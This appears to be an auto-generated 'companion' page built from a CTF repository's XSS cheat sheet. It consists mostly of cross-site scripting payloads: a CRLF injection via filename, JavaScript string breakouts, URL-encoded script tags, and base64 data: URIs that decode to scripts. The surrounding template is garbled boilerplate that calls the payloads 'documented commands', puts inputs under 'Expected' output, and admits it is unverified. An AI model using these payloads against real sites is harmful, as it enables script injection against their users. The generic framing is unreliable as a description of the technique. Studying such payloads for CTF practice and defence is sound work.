# XSS

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3C6AFA3B487F770B`
> Repository: thezakman/CTF-Heaven
> Original path: Attacks/XSS.md
> Source: https://github.com/thezakman/CTF-Heaven/blob/c745137481e79cb59b193fe95865d50a70957975/Attacks/XSS.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** CTF Heaven
**Difficulty:** 

## Description

Public ctf heaven write-up for XSS.

## Concept

Reproduce the documented solution for XSS and recover the flag.

## Objective

Reproduce the documented solution for XSS and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
">

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
in some cases you can do a crlf injection via filename
x.png%22%0d%0a%0d%0a%0d%0aalert(1)

this will cause Content-Disposition to throw its content into the file

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** ','z':alert(1)//
http://example.com/','z':alert(1)//

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** %3c%2fscript%3e%3cscript%3ealert(1)%3c%2fscript%3e

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
#data:text/html;base64,PHNjcmlwdD5hbGVydCgnaGknKTs8L3NjcmlwdD4=

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:
data:text/html;var%20text=text;var%20html=html;alert(xss)//;base64,PGh0bWw+PGJvZHkgb25sb2FkPXhzcygpPjxzY3JpcHQ+IGZ1bmN0aW9uIHhzcygpIHsgcGFyZW50LnBvc3RNZXNzYWdlKHsneHNzJzogIm4wdG0zIn0sICcqJyk7IH07IDwvc2NyaXB0Pg==

## Source

- Repository: `thezakman/CTF-Heaven`
- Path: `Attacks/XSS.md`
- Commit: `c745137481e79cb59b193fe95865d50a70957975`
- URL: https://github.com/thezakman/CTF-Heaven/blob/c745137481e79cb59b193fe95865d50a70957975/Attacks/XSS.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
